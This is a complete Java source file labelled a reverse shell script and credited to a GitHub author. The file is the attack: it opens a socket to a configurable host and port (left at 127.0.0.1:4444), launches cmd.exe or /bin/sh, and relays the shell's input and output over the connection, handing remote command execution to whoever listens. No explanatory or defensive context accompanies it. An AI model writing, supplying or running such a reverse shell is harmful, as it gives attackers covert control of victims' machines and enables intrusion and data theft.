/* AUTHOR: MatrixTM26
 * GITHUB: https://github.com/MatrixTM26
 * JAVA reverse shell script
 */

import java.io.*;
import java.net.*;

public class Shell {

    public static void main(String[] args) {
        try {
            String Host = "127.0.0.1";
            int Port = 4444;
            String cmd = System.getProperty("os.name").toLowerCase().contains("win") ? "cmd.exe" : "/bin/sh";

            Socket socket = new Socket(Host, Port);
            Process process = new ProcessBuilder(cmd).redirectErrorStream(true).start();

            InputStream processOut = process.getInputStream();
            OutputStream processIn = process.getOutputStream();
            InputStream socketIn = socket.getInputStream();
            OutputStream socketOut = socket.getOutputStream();

            Thread input = new Thread(() -> {
                try {
                    byte[] buffer = new byte[8192];
                    int length;
                    while ((length = socketIn.read(buffer)) != -1) {
                        processIn.write(buffer, 0, length);
                        processIn.flush();
                    }
                } catch (Exception e) {
                }
            });

            Thread output = new Thread(() -> {
                try {
                    byte[] buffer = new byte[8192];
                    int length;
                    while ((length = processOut.read(buffer)) != -1) {
                        socketOut.write(buffer, 0, length);
                        socketOut.flush();
                    }
                } catch (Exception e) {
                }
            });

            input.start();
            output.start();
            input.join();
            output.join();

            socket.close();
            process.destroy();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
